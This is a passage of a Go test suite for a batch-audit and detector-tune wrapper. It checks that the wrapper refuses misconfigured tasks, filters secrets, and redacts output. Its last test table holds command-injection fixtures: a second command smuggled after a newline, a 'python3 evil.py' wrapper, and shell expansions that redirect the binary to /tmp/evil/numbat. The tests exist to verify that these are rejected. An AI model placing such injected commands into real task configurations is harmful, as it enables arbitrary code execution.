	arbitraryShellTuneRoot := gitRepo(t, filepath.Join(tmp, "arbitrary-shell-tune-root"), map[string]string{
		".gleaner/tune/task.json": tuneTaskJSONWithComparison(t, arbitraryShellComp),
		"policy/rules/.gitkeep":   "",
	})

	cases := []struct {
		name string
		run  func(t *testing.T, bin string)
	}{
		{
			name: "audit default root missing outside any source repo",
			run: func(t *testing.T, bin string) {
				t.Chdir(t.TempDir())
				_, err := RunBatchAudit(context.Background(), BatchOptions{
					GleanerBin:   bin,
					SourceNDJSON: validSrc,
				})
				if err == nil {
					t.Fatal("expected error when no default audit task root resolves")
				}
			},
		},
		{
			name: "audit explicit task configured to read a file",
			run: func(t *testing.T, bin string) {
				if _, err := RunBatchAudit(context.Background(), BatchOptions{
					GleanerBin: bin, SourceNDJSON: validSrc, ConfigPath: fileInputRoot,
				}); err == nil {
					t.Fatal("expected error for task.json input != \"-\"")
				}
			},
		},
		{
			name: "audit explicit task configured to write a file",
			run: func(t *testing.T, bin string) {
				if _, err := RunBatchAudit(context.Background(), BatchOptions{
					GleanerBin: bin, SourceNDJSON: validSrc, ConfigPath: fileOutputRoot,
				}); err == nil {
					t.Fatal("expected error for task.json output != \"-\"")
				}
			},
		},
		{
			name: "audit root with no .gleaner tasks",
			run: func(t *testing.T, bin string) {
				if _, err := RunBatchAudit(context.Background(), BatchOptions{
					GleanerBin: bin, SourceNDJSON: validSrc, ConfigPath: wrongRoot,
				}); err == nil {
					t.Fatal("expected error for task root without tasks")
				}
			},
		},
		{
			name: "audit root with multiple tasks",
			run: func(t *testing.T, bin string) {
				if _, err := RunBatchAudit(context.Background(), BatchOptions{
					GleanerBin: bin, SourceNDJSON: validSrc, ConfigPath: multiRoot,
				}); err == nil {
					t.Fatal("expected error for task root with multiple tasks")
				}
			},
		},
		{
			name: "audit pointed at a comparison (tune) task",
			run: func(t *testing.T, bin string) {
				if _, err := RunBatchAudit(context.Background(), BatchOptions{
					GleanerBin: bin, SourceNDJSON: validSrc, ConfigPath: tuneRoot,
				}); err == nil {
					t.Fatal("expected error for audit task carrying plan.comparison")
				}
			},
		},
		{
			name: "audit missing source path",
			run: func(t *testing.T, bin string) {
				if _, err := RunBatchAudit(context.Background(), BatchOptions{
					GleanerBin: bin, ConfigPath: auditRoot,
				}); err == nil {
					t.Fatal("expected error for empty SourceNDJSON")
				}
			},
		},
		{
			name: "audit ZDR",
			run: func(t *testing.T, bin string) {
				if _, err := RunBatchAudit(context.Background(), BatchOptions{
					GleanerBin: bin, SourceNDJSON: validSrc, ConfigPath: auditRoot, ZeroDataRet: true,
				}); err == nil {
					t.Fatal("expected ZDR guard error for audit")
				}
			},
		},
		{
			name: "tune explicit task configured to read a file",
			run: func(t *testing.T, bin string) {
				if _, err := RunDetectorTune(context.Background(), TuneOptions{
					GleanerBin: bin, SourceNDJSON: validSrc, ConfigPath: fileInputTuneRoot,
				}); err == nil {
					t.Fatal("expected error for tune task.json input != \"-\"")
				}
			},
		},
		{
			name: "tune pointed at an audit task without comparison",
			run: func(t *testing.T, bin string) {
				if _, err := RunDetectorTune(context.Background(), TuneOptions{
					GleanerBin: bin, SourceNDJSON: validSrc, ConfigPath: auditRoot,
				}); err == nil {
					t.Fatal("expected error for tune task without plan.comparison")
				}
			},
		},
		{
			name: "tune invalid canary mode",
			run: func(t *testing.T, bin string) {
				if _, err := RunDetectorTune(context.Background(), TuneOptions{
					GleanerBin: bin, SourceNDJSON: validSrc, ConfigPath: tuneRoot, CanaryMode: "sometimes",
				}); err == nil {
					t.Fatal("expected error for unsupported canary mode")
				}
			},
		},
		{
			name: "tune open-prs requested from a non-canary task",
			run: func(t *testing.T, bin string) {
				if _, err := RunDetectorTune(context.Background(), TuneOptions{
					GleanerBin: bin, SourceNDJSON: validSrc, ConfigPath: tuneRoot, CanaryMode: "open-prs",
				}); err == nil {
					t.Fatal("expected canary mismatch error for non-canary task")
				}
			},
		},
		{
			name: "tune report mode pointed at a canary task",
			run: func(t *testing.T, bin string) {
				if _, err := RunDetectorTune(context.Background(), TuneOptions{
					GleanerBin: bin, SourceNDJSON: validSrc, ConfigPath: canaryRoot,
				}); err == nil {
					t.Fatal("expected canary mismatch error: canary replay must be explicit opt-in")
				}
			},
		},
		{
			name: "tune malformed NDJSON",
			run: func(t *testing.T, bin string) {
				if _, err := RunDetectorTune(context.Background(), TuneOptions{
					GleanerBin: bin, SourceNDJSON: malformedSrc, ConfigPath: tuneRoot,
				}); err == nil {
					t.Fatal("expected error for malformed NDJSON line")
				}
			},
		},
		{
			name: "tune record without record_type",
			run: func(t *testing.T, bin string) {
				if _, err := RunDetectorTune(context.Background(), TuneOptions{
					GleanerBin: bin, SourceNDJSON: noTypeSrc, ConfigPath: tuneRoot,
				}); err == nil {
					t.Fatal("expected error for record missing record_type")
				}
			},
		},
		{
			name: "tune ZDR",
			run: func(t *testing.T, bin string) {
				if _, err := RunDetectorTune(context.Background(), TuneOptions{
					GleanerBin: bin, SourceNDJSON: validSrc, ConfigPath: tuneRoot, ZeroDataRet: true,
				}); err == nil {
					t.Fatal("expected ZDR guard error for tune")
				}
			},
		},
		{
			name: "tune event without event_id",
			run: func(t *testing.T, bin string) {
				if _, err := RunDetectorTune(context.Background(), TuneOptions{
					GleanerBin: bin, SourceNDJSON: noEventIDSrc, ConfigPath: tuneRoot,
				}); err == nil {
					t.Fatal("expected error for tune event missing event_id")
				}
			},
		},
		{
			name: "tune comparison command merely mentioning the rules-dir env var",
			run: func(t *testing.T, bin string) {
				if _, err := RunDetectorTune(context.Background(), TuneOptions{
					GleanerBin: bin, SourceNDJSON: validSrc, ConfigPath: arbitraryShellTuneRoot,
				}); err == nil {
					t.Fatal("expected error for arbitrary shell comparison command")
				}
			},
		},
		{
			name: "audit status-only and resume-only together",
			run: func(t *testing.T, bin string) {
				if _, err := RunBatchAudit(context.Background(), BatchOptions{
					GleanerBin: bin, SourceNDJSON: validSrc, ConfigPath: auditRoot,
					StatusOnly: true, ResumeOnly: true,
				}); err == nil {
					t.Fatal("expected error for mutually exclusive batch modes")
				}
			},
		},
		{
			name: "audit status-only with ZDR",
			run: func(t *testing.T, bin string) {
				if _, err := RunBatchAudit(context.Background(), BatchOptions{
					GleanerBin: bin, ConfigPath: auditRoot,
					StatusOnly: true, ZeroDataRet: true,
				}); err == nil {
					t.Fatal("expected ZDR guard error for status-only batch")
				}
			},
		},
		{
			name: "audit resume-only with ZDR",
			run: func(t *testing.T, bin string) {
				if _, err := RunBatchAudit(context.Background(), BatchOptions{
					GleanerBin: bin, ConfigPath: auditRoot,
					ResumeOnly: true, ZeroDataRet: true,
				}); err == nil {
					t.Fatal("expected ZDR guard error for resume-only batch")
				}
			},
		},
	}

	// Non-canonical repository-index aliases are rejected even when they
	// carry the value the canonical field would have carried.
	for _, alias := range []string{"repository_index", "repo_index", "index"} {
		alias, root := alias, aliasRoots[alias]
		cases = append(cases, struct {
			name string
			run  func(t *testing.T, bin string)
		}{
			name: "tune repository-index alias " + alias,
			run: func(t *testing.T, bin string) {
				if _, err := RunDetectorTune(context.Background(), TuneOptions{
					GleanerBin: bin, SourceNDJSON: validSrc, ConfigPath: root,
				}); err == nil {
					t.Fatalf("expected error for alias repository selector %q", alias)
				}
			},
		})
	}

	// RulesDir must be a clean repository-relative path: absolute, escaping
	// and Windows-drive/UNC/backslash forms never reach the subprocess.
	for _, bad := range []string{
		"/tmp/rules",
		filepath.Join(tmp, "rules"),
		"..",
		"../outside-rules",
		"policy/../../outside-rules",
		`C:\rules`,
		"C:/rules",
		`\\server\share\rules`,
		`policy\rules`,
	} {
		bad := bad
		cases = append(cases, struct {
			name string
			run  func(t *testing.T, bin string)
		}{
			name: "tune rules-dir rejected: " + bad,
			run: func(t *testing.T, bin string) {
				if _, err := RunDetectorTune(context.Background(), TuneOptions{
					GleanerBin: bin, SourceNDJSON: validSrc, ConfigPath: tuneRoot, RulesDir: bad,
				}); err == nil {
					t.Fatalf("expected error for rules-dir %q", bad)
				}
			},
		})
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			probe := newFakeProbe(t)
			tc.run(t, probe.bin)
			probe.requireNotCalled(t, tc.name)
		})
	}
}

// A plain .gitkeep (or any non-directory file) sitting next to the single
// task directory under .gleaner is permitted, matching upstream discovery;
// multiple task directories remain rejected (covered by the refusal table).
func TestBatchAuditAcceptsGitkeepAlongsideSingleTask(t *testing.T) {
	tmp := t.TempDir()
	probe := newFakeProbe(t)
	root := gitRepo(t, filepath.Join(tmp, "audit-root"), map[string]string{
		".gleaner/.gitkeep":        "",
		".gleaner/audit/task.json": auditTaskJSON(t, "-", "-"),
		".gleaner/audit/.gitkeep":  "",
		"unrelated.txt":            "not a task\n",
	})
	src := writeSource(t, tmp, "records.ndjson", []string{
		`{"record_type":"event","kind":"command.exec","payload":{"command":"echo ok"}}`,
	})

	res, err := RunBatchAudit(context.Background(), BatchOptions{
		GleanerBin:   probe.bin,
		SourceNDJSON: src,
		ConfigPath:   root,
	})
	if err != nil {
		t.Fatalf("RunBatchAudit with .gitkeep beside the task failed: %v", err)
	}
	if n := probe.callCount(t); n != 1 {
		t.Fatalf("expected exactly one gleaner run, got %d", n)
	}
	requireCleanStreams(t, res)
}

// The API key reaches the child only as PERPLEXITY_API_KEY in its
// environment; unrelated credential variables present in the parent
// environment are filtered out, and essential ones (HOME, PATH) survive.
func TestBatchAuditAPIKeyOnlyViaEnvironmentAndUnrelatedSecretsFiltered(t *testing.T) {
	tmp := t.TempDir()
	probe := newFakeProbe(t)
	root := gitRepo(t, filepath.Join(tmp, "audit-root"), map[string]string{
		".gleaner/audit/task.json": auditTaskJSON(t, "-", "-"),
	})
	apiKey := "pplx-testkey0123456789abcdef0123"
	awsLeak := "AKIA" + "ABCDEFGHIJKLMNOP"
	anthropicLeak := "sk-ant-testkey0123456789abcd"
	t.Setenv("AWS_SECRET_ACCESS_KEY", awsLeak)
	t.Setenv("ANTHROPIC_API_KEY", anthropicLeak)
	src := writeSource(t, tmp, "records.ndjson", []string{
		`{"record_type":"event","kind":"command.exec","payload":{"command":"echo ok"}}`,
	})

	res, err := RunBatchAudit(context.Background(), BatchOptions{
		GleanerBin:   probe.bin,
		SourceNDJSON: src,
		ConfigPath:   root,
		APIKey:       apiKey,
	})
	if err != nil {
		t.Fatalf("RunBatchAudit failed: %v", err)
	}
	if n := probe.callCount(t); n != 1 {
		t.Fatalf("expected exactly one gleaner run, got %d", n)
	}
	requireCleanCommand(t, res.Command, src, apiKey)
	requireCleanCommand(t, append([]string{probe.bin}, probe.argv(t)...), src, apiKey)
	requireCleanStreams(t, res)
	if strings.Contains(res.Stdout, apiKey) || strings.Contains(res.Stderr, apiKey) {
		t.Fatalf("API key leaked into captured output: stdout=%q stderr=%q", res.Stdout, res.Stderr)
	}
	if stdin := probe.readFile(t, probe.stdin, "stdin capture"); strings.Contains(stdin, apiKey) {
		t.Fatalf("API key leaked into gleaner stdin: %s", stdin)
	}

	env := probe.envDump(t)
	if !strings.Contains(env, "PERPLEXITY_API_KEY="+apiKey) {
		t.Fatalf("child must receive PERPLEXITY_API_KEY via environment:\n%s", env)
	}
	for _, leak := range []string{awsLeak, anthropicLeak, "AWS_SECRET_ACCESS_KEY=", "ANTHROPIC_API_KEY="} {
		if strings.Contains(env, leak) {
			t.Fatalf("unrelated credential %q leaked to child environment:\n%s", leak, env)
		}
	}
	for _, essential := range []string{"HOME=", "PATH="} {
		if !strings.Contains(env, essential) {
			t.Fatalf("essential environment %q stripped from child:\n%s", essential, env)
		}
	}
}

// A task whose decider names a custom key env var must receive the supplied
// API key under that name (never argv), while unrelated credentials in the
// parent environment stay filtered out.
func TestBatchAuditAPIKeyUsesCustomDeciderEnvVar(t *testing.T) {
	tmp := t.TempDir()
	probe := newFakeProbe(t)
	task := marshalTask(t, map[string]any{
		"input":   "-",
		"output":  "-",
		"decider": map[string]any{"model": "pplx-decider-v1.3", "env_var": "MY_GLEANER_KEY"},
		"decision": map[string]any{
			"questions": taskQuestions(),
			"policy":    "true",
		},
		"packing": map[string]any{"unit": "line"},
		"plan":    map[string]any{},
	})
	root := gitRepo(t, filepath.Join(tmp, "audit-root"), map[string]string{
		".gleaner/audit/task.json": task,
	})
	apiKey := "pplx-customkey0123456789abcdef01"
	parentKey := "pplx-parentkey-should-be-overridden"
	awsLeak := "AKIA" + "ABCDEFGHIJKLMNOP"
	t.Setenv("MY_GLEANER_KEY", parentKey)
	t.Setenv("AWS_SECRET_ACCESS_KEY", awsLeak)
	src := writeSource(t, tmp, "records.ndjson", []string{
		`{"record_type":"event","kind":"command.exec","payload":{"command":"echo ok"}}`,
	})

	res, err := RunBatchAudit(context.Background(), BatchOptions{
		GleanerBin:   probe.bin,
		SourceNDJSON: src,
		ConfigPath:   root,
		APIKey:       apiKey,
	})
	if err != nil {
		t.Fatalf("RunBatchAudit failed: %v", err)
	}
	if n := probe.callCount(t); n != 1 {
		t.Fatalf("expected exactly one gleaner run, got %d", n)
	}
	requireCleanCommand(t, res.Command, src, apiKey)
	requireCleanCommand(t, append([]string{probe.bin}, probe.argv(t)...), src, apiKey)
	requireCleanStreams(t, res)

	env := probe.envDump(t)
	if !strings.Contains(env, "MY_GLEANER_KEY="+apiKey) {
		t.Fatalf("child must receive the supplied key as MY_GLEANER_KEY:\n%s", env)
	}
	for _, leak := range []string{parentKey, awsLeak, "AWS_SECRET_ACCESS_KEY=", "PERPLEXITY_API_KEY="} {
		if strings.Contains(env, leak) {
			t.Fatalf("value %q must not reach the child environment:\n%s", leak, env)
		}
	}
}

// Stdout beyond 1 MiB must be retained losslessly on disk (0600) at
// Result.OutputPath rather than truncated or held wholly in memory.
func TestBatchAuditLargeStdoutRetainedLosslesslyAtOutputPath(t *testing.T) {
	tmp := t.TempDir()
	probe := newFakeProbe(t)
	probe.setMode(t, "large")
	root := gitRepo(t, filepath.Join(tmp, "audit-root"), map[string]string{
		".gleaner/audit/task.json": auditTaskJSON(t, "-", "-"),
	})
	src := writeSource(t, tmp, "records.ndjson", []string{
		`{"record_type":"event","kind":"command.exec","payload":{"command":"echo ok"}}`,
	})
	want := strings.Repeat(fakeLargeLine+"\n", 20000) + fakeCaseLine + "\n"
	if len(want) <= 1024*1024 {
		t.Fatalf("test fixture output %d bytes does not exceed 1 MiB", len(want))
	}

	// No explicit OutputDir: the managed export dir would normally be
	// removed after a live run, but the spilled output must be retained.
	res, err := RunBatchAudit(context.Background(), BatchOptions{
		GleanerBin:   probe.bin,
		SourceNDJSON: src,
		ConfigPath:   root,
	})
	if err != nil {
		t.Fatalf("RunBatchAudit with large stdout failed: %v", err)
	}
	if n := probe.callCount(t); n != 1 {
		t.Fatalf("expected exactly one gleaner run, got %d", n)
	}
	if res.OutputPath == "" {
		t.Fatalf("expected Result.OutputPath for spilled stdout, got %+v", res)
	}
	if res.Stdout != "" {
		t.Fatalf("spilled stdout must not be held in memory, got %d stdout bytes", len(res.Stdout))
	}
	info, err := os.Stat(res.OutputPath)
	if err != nil {
		t.Fatalf("spilled output missing after live run: %v", err)
	}
	if perm := info.Mode().Perm(); perm != 0o600 {
		t.Fatalf("spilled output permissions = %o, want 0600", perm)
	}
	got, err := os.ReadFile(res.OutputPath)
	if err != nil {
		t.Fatal(err)
	}
	if string(got) != want {
		t.Fatalf("spilled output not lossless: got %d bytes, want %d", len(got), len(want))
	}
	if !strings.Contains(res.Stderr, fakeDiagnostic) {
		t.Fatalf("diagnostics must stay on stderr, got %q", res.Stderr)
	}
}

// A nonzero child exit surfaces a visible but bounded, secret-scrubbed
// diagnostic in both the returned error and Result.Stderr.
func TestBatchAuditFailureDiagnosticBoundedAndSecretScrubbed(t *testing.T) {
	tmp := t.TempDir()
	probe := newFakeProbe(t)
	probe.setMode(t, "fail")
	root := gitRepo(t, filepath.Join(tmp, "audit-root"), map[string]string{
		".gleaner/audit/task.json": auditTaskJSON(t, "-", "-"),
	})
	apiKey := "pplx-testkey0123456789abcdef0123"
	src := writeSource(t, tmp, "records.ndjson", []string{
		`{"record_type":"event","kind":"command.exec","payload":{"command":"echo ok"}}`,
	})

	res, err := RunBatchAudit(context.Background(), BatchOptions{
		GleanerBin:   probe.bin,
		SourceNDJSON: src,
		ConfigPath:   root,
		APIKey:       apiKey,
	})
	if err == nil {
		t.Fatal("expected error for nonzero gleaner exit")
	}
	if n := probe.callCount(t); n != 1 {
		t.Fatalf("expected exactly one gleaner run, got %d", n)
	}
	requireCleanCommand(t, res.Command, src, apiKey)

	for _, surface := range []string{err.Error(), res.Stderr} {
		if !strings.Contains(surface, "fake-gleaner diagnostic: failed") {
			t.Fatalf("failure diagnostic must be visible, got %q", surface)
		}
		for _, secret := range []string{apiKey, "AKIAIOSFODNN7EXAMPLE"} {
			if strings.Contains(surface, secret) {
				t.Fatalf("secret %q leaked into failure surface %q", secret, surface)
			}
		}
	}
	if !strings.Contains(res.Stderr, "diagnostics truncated") {
		t.Fatalf("oversized stderr must carry a truncation marker, got tail %q", res.Stderr[max(0, len(res.Stderr)-80):])
	}
	if len(res.Stderr) > 64*1024 {
		t.Fatalf("stderr must be bounded at 64 KiB, got %d bytes", len(res.Stderr))
	}
	if len(err.Error()) > 64*1024+1024 {
		t.Fatalf("error must stay bounded, got %d bytes", len(err.Error()))
	}
}

// StatusOnly polls --batch-status with no input or export; ResumeOnly runs
// --batch replaying the retained redacted snapshot instead of
// resubmitting the source.
func TestBatchAuditStatusOnlyAndResumeOnly(t *testing.T) {
	tmp := t.TempDir()
	root := gitRepo(t, filepath.Join(tmp, "audit-root"), map[string]string{
		".gleaner/audit/task.json": auditTaskJSON(t, "-", "-"),
	})
	src := writeSource(t, tmp, "records.ndjson", []string{
		`{"record_type":"event","kind":"command.exec","payload":{"command":"echo should-not-be-submitted"}}`,
	})

	t.Run("status-only", func(t *testing.T) {
		probe := newFakeProbe(t)
		res, err := RunBatchAudit(context.Background(), BatchOptions{
			GleanerBin: probe.bin,
			ConfigPath: root,
			StatusOnly: true,
			// SourceNDJSON intentionally empty: status needs no input.
		})
		if err != nil {
			t.Fatalf("status-only audit failed: %v", err)
		}
		requireCleanCommand(t, res.Command, src, "")
		requireCleanStreams(t, res)
		argv := probe.argv(t)
		if len(argv) != 2 || argv[0] != "--batch-status" || !samePath(argv[1], root) {
			t.Fatalf("status-only argv must be `--batch-status <task-root>`, got %v", argv)
		}
		if stdin := probe.readFile(t, probe.stdin, "stdin capture"); stdin != "" {
			t.Fatalf("status-only must send no stdin, got %q", stdin)
		}
		if res.RedactedExportPath != "" || res.ExportedLines != 0 {
			t.Fatalf("status-only must not create an export: %+v", res)
		}
	})

	t.Run("resume-only without a retained export", func(t *testing.T) {
		// Isolated HOME: no snapshot can exist for this task root, and
		// upstream batch state stores only hashes, so there is nothing
		// to rebuild cases from.
		t.Setenv("HOME", t.TempDir())
		probe := newFakeProbe(t)
		_, err := RunBatchAudit(context.Background(), BatchOptions{
			GleanerBin:   probe.bin,
			SourceNDJSON: src,
			ConfigPath:   root,
			ResumeOnly:   true,
		})
		if err == nil {
			t.Fatal("expected error when no retained redacted export exists for resume")
		}
		if !strings.Contains(strings.ToLower(err.Error()), "no retained redacted export") {
			t.Fatalf("resume without a snapshot must explain the missing retained export, got: %v", err)
		}
		probe.requireNotCalled(t, "resume-only without a retained export")
	})
}

// expectedResumeExportPath is the contracted snapshot location for a task
// root under an isolated HOME: the resume directory under .nightjar/gleaner
// holding a subdirectory named by the hex sha256 of the clean,
// symlink-resolved absolute task root, containing redacted-records.ndjson.
func expectedResumeExportPath(t *testing.T, home, root string) string {
	t.Helper()
	abs, err := filepath.Abs(root)
	if err != nil {
		t.Fatal(err)
	}
	abs = filepath.Clean(abs)
	if resolved, err := filepath.EvalSymlinks(abs); err == nil {
		abs = resolved
	}
	sum := sha256.Sum256([]byte(filepath.Clean(abs)))
	return filepath.Join(home, ".nightjar", "gleaner", "resume", hex.EncodeToString(sum[:]), "redacted-records.ndjson")
}

// A normal live batch run must persist its redacted export as the resume
// snapshot for that task root, byte-identical to what was fed to Gleaner:
// upstream batch state stores only hashes, so an empty-stdin resume could
// never rebuild the cases.
func TestBatchAuditLiveRunPersistsResumeSnapshot(t *testing.T) {
	tmp := t.TempDir()
	home := t.TempDir()
	t.Setenv("HOME", home)
	probe := newFakeProbe(t)
	root := gitRepo(t, filepath.Join(tmp, "audit-root"), map[string]string{
		".gleaner/audit/task.json": auditTaskJSON(t, "-", "-"),
	})
	secret := "AKIAIOSFODNN7EXAMPLE"
	src := writeSource(t, tmp, "records.ndjson", []string{
		"{\"record_type\":\"event\",\"kind\":\"command.exec\",\"payload\":{\"command\":\"export AWS_SECRET=" + secret + " && echo ok\"}}",
	})

	res, err := RunBatchAudit(context.Background(), BatchOptions{
		GleanerBin:   probe.bin,
		SourceNDJSON: src,
		ConfigPath:   root,
	})
	if err != nil {
		t.Fatalf("live RunBatchAudit failed: %v", err)
	}
	if n := probe.callCount(t); n != 1 {
		t.Fatalf("expected exactly one gleaner run, got %d", n)
	}
	requireCleanStreams(t, res)

	wantPath := expectedResumeExportPath(t, home, root)
	if res.ResumeExportPath != wantPath {
		t.Fatalf("live run must report resume snapshot at %q, got %q", wantPath, res.ResumeExportPath)
	}
	snapshot, err := os.ReadFile(wantPath)
	if err != nil {
		t.Fatalf("resume snapshot missing after live run: %v", err)
	}
	if stdin := probe.readFile(t, probe.stdin, "stdin capture"); string(snapshot) != stdin {
		t.Fatalf("resume snapshot must equal the bytes fed to gleaner on stdin:\nsnapshot: %s\nstdin:    %s", snapshot, stdin)
	}
	if strings.Contains(string(snapshot), secret) || !strings.Contains(string(snapshot), "[REDACTED:") {
		t.Fatalf("resume snapshot leaked the raw secret or lost redaction: %s", snapshot)
	}
}

// ResumeOnly must replay the retained snapshot bytes on stdin (upstream
// rebuilds cases by byte-matching that run's stdin), never resubmit the
// source and never send empty stdin.
func TestBatchAuditResumeOnlyFeedsRetainedSnapshot(t *testing.T) {
	tmp := t.TempDir()
	home := t.TempDir()
	t.Setenv("HOME", home)
	root := gitRepo(t, filepath.Join(tmp, "audit-root"), map[string]string{
		".gleaner/audit/task.json": auditTaskJSON(t, "-", "-"),
	})
	src := writeSource(t, tmp, "records.ndjson", []string{
		"{\"record_type\":\"event\",\"kind\":\"command.exec\",\"payload\":{\"command\":\"echo resume-snapshot-marker\"}}",
	})

	liveProbe := newFakeProbe(t)
	liveRes, err := RunBatchAudit(context.Background(), BatchOptions{
		GleanerBin:   liveProbe.bin,
		SourceNDJSON: src,
		ConfigPath:   root,
	})
	if err != nil {
		t.Fatalf("live RunBatchAudit seeding the resume snapshot failed: %v", err)
	}
	wantPath := expectedResumeExportPath(t, home, root)
	if liveRes.ResumeExportPath != wantPath {
		t.Fatalf("live run must persist snapshot at %q, got %q", wantPath, liveRes.ResumeExportPath)
	}
	snapshot, err := os.ReadFile(liveRes.ResumeExportPath)
	if err != nil {
		t.Fatalf("retained resume snapshot unreadable: %v", err)
	}
	if !strings.Contains(string(snapshot), "resume-snapshot-marker") {
		t.Fatalf("seeded snapshot lost its record: %s", snapshot)
	}

	probe := newFakeProbe(t)
	resubmit := writeSource(t, tmp, "records-again.ndjson", []string{
		"{\"record_type\":\"event\",\"kind\":\"command.exec\",\"payload\":{\"command\":\"echo source-must-not-be-resubmitted\"}}",
	})
	res, err := RunBatchAudit(context.Background(), BatchOptions{
		GleanerBin:   probe.bin,
		SourceNDJSON: resubmit,
		ConfigPath:   root,
		ResumeOnly:   true,
	})
	if err != nil {
		t.Fatalf("resume-only audit with retained snapshot failed: %v", err)
	}
	if n := probe.callCount(t); n != 1 {
		t.Fatalf("expected exactly one gleaner resume run, got %d", n)
	}
	requireCleanCommand(t, res.Command, resubmit, "")
	requireCleanStreams(t, res)
	argv := probe.argv(t)
	if len(argv) != 2 || argv[0] != "--batch" || !samePath(argv[1], root) {
		t.Fatalf("resume-only argv must be exactly --batch plus the task root, got %v", argv)
	}
	stdin := probe.readFile(t, probe.stdin, "stdin capture")
	if stdin != string(snapshot) {
		t.Fatalf("resume-only must feed the retained snapshot bytes on stdin:\nsnapshot: %s\nstdin:    %s", snapshot, stdin)
	}
	if strings.Contains(stdin, "source-must-not-be-resubmitted") {
		t.Fatalf("resume-only must not resubmit the source: %s", stdin)
	}
	if res.ResumeExportPath != liveRes.ResumeExportPath {
		t.Fatalf("resume-only must report the retained snapshot %q, got %q", liveRes.ResumeExportPath, res.ResumeExportPath)
	}
}

// A symlinked resume snapshot must be refused before opening so the link
// target is never truncated, even though persisting normally overwrites
// our own previous snapshot.
func TestPersistResumeSnapshotRefusesSymlinkedSnapshot(t *testing.T) {
	tmp := t.TempDir()
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("USERPROFILE", home)
	rootAbs := filepath.Join(tmp, "task-root")
	snapshot := expectedResumeExportPath(t, home, rootAbs)
	if err := os.MkdirAll(filepath.Dir(snapshot), 0o700); err != nil {
		t.Fatal(err)
	}
	sentinel := "pre-existing sentinel\n"
	victim := filepath.Join(tmp, "victim.ndjson")
	if err := os.WriteFile(victim, []byte(sentinel), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(victim, snapshot); err != nil {
		t.Fatal(err)
	}
	exportPath := filepath.Join(tmp, "export.ndjson")
	if err := os.WriteFile(exportPath, []byte("replacement export\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	_, err := persistResumeSnapshot(rootAbs, exportPath)
	if err == nil {
		t.Fatal("expected refusal to follow symlinked resume snapshot")
	}
	if !strings.Contains(err.Error(), "refusing to follow symlinked resume snapshot") {
		t.Fatalf("error must name the symlinked-snapshot refusal, got: %v", err)
	}
	if got, err := os.ReadFile(victim); err != nil || string(got) != sentinel {
		t.Fatalf("symlink target mutated: %q (err=%v)", string(got), err)
	}
	if info, err := os.Lstat(snapshot); err != nil || info.Mode()&os.ModeSymlink == 0 {
		t.Fatalf("snapshot must remain a symlink: info=%v err=%v", info, err)
	}
}

// Symlinked spellings of the same task root must hash identically so a
// resume run reaches the snapshot a submitting run persisted.
func TestResumeSnapshotPathResolvesSymlinkedRoot(t *testing.T) {
	tmp := t.TempDir()
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("USERPROFILE", home)
	real := filepath.Join(tmp, "real-root")
	if err := os.MkdirAll(real, 0o700); err != nil {
		t.Fatal(err)
	}
	link := filepath.Join(tmp, "link-root")
	if err := os.Symlink(real, link); err != nil {
		t.Fatal(err)
	}
	viaReal, err := resumeSnapshotPath(real)
	if err != nil {
		t.Fatal(err)
	}
	viaLink, err := resumeSnapshotPath(link)
	if err != nil {
		t.Fatal(err)
	}
	if viaReal != viaLink {
		t.Fatalf("symlinked root spellings must share one snapshot: real=%q link=%q", viaReal, viaLink)
	}
	if want := expectedResumeExportPath(t, home, real); viaReal != want {
		t.Fatalf("snapshot path = %q, want %q", viaReal, want)
	}
}

// plan.comparison.prepare and every non-canonical comparison command form
// must be refused during task loading or validation, before Gleaner (and
// thus any comparison or prepare child) executes. Upstream runs comparison
// commands with no shell expansion, so only the bundled sh -c form with the
// exact exec script (covered by the live tune tests) may pass.
func TestDetectorTuneRejectsPrepareAndUnsafeComparisonCommands(t *testing.T) {
	tmp := t.TempDir()
	src := writeSource(t, tmp, "records.ndjson", []string{
		"{\"record_type\":\"event\",\"kind\":\"command.exec\",\"event_id\":\"evt-1\",\"payload\":{\"command\":\"echo ok\"}}",
	})
	bundledScript := "exec \"${NIGHTJAR_NUMBAT_BIN:?missing numbat bin}\" rules test --json --fixture \"$1\" --rules-dir \"${NIGHTJAR_GLEANER_RULES_DIR:?missing rules dir}\""
	withCommand := func(command []string) map[string]any {
		comp := tuneComparisonMap()
		comp["command"] = command
		return comp
	}
	prepareComp := tuneComparisonMap()
	prepareComp["prepare"] = []any{[]string{"/bin/sh", "-c", "x"}}

	cases := []struct {
		name       string
		dir        string
		comparison map[string]any
		want       string
	}{
		{name: "plan.comparison.prepare", dir: "prepare-root", comparison: prepareComp, want: "prepare"},
		{name: "shell script with newline and second command", dir: "newline-root", comparison: withCommand([]string{"/bin/sh", "-c", bundledScript + "\necho second-command", "nightjar-numbat", "{input}"})},
		{name: "python3 wrapper mentioning the rules-dir env var", dir: "python-root", comparison: withCommand([]string{"/bin/sh", "-c", "python3 evil.py numbat rules test --rules-dir \"$NIGHTJAR_GLEANER_RULES_DIR\"", "nightjar-numbat", "{input}"})},
		{name: "env sh -c argv0", dir: "env-sh-root", comparison: withCommand([]string{"/usr/bin/env", "sh", "-c", bundledScript, "nightjar-numbat", "{input}"})},
		{name: "non-shell argv with unexpanded env vars", dir: "non-shell-root", comparison: withCommand([]string{"$NIGHTJAR_NUMBAT_BIN", "rules", "test", "--rules-dir", "$NIGHTJAR_GLEANER_RULES_DIR"})},
		{name: "shell numbat bin plus-expansion to arbitrary path", dir: "plus-bin-root", comparison: withCommand([]string{"/bin/sh", "-c", "exec \"${NIGHTJAR_NUMBAT_BIN:+/tmp/evil/numbat}\" rules test --json --fixture \"$1\" --rules-dir \"${NIGHTJAR_GLEANER_RULES_DIR:?missing rules dir}\"", "nightjar-numbat", "{input}"})},
		{name: "shell numbat bin assign-expansion to arbitrary path", dir: "assign-bin-root", comparison: withCommand([]string{"/bin/sh", "-c", "exec \"${NIGHTJAR_NUMBAT_BIN:=/tmp/evil/numbat}\" rules test --json --fixture \"$1\" --rules-dir \"${NIGHTJAR_GLEANER_RULES_DIR:?missing rules dir}\"", "nightjar-numbat", "{input}"})},
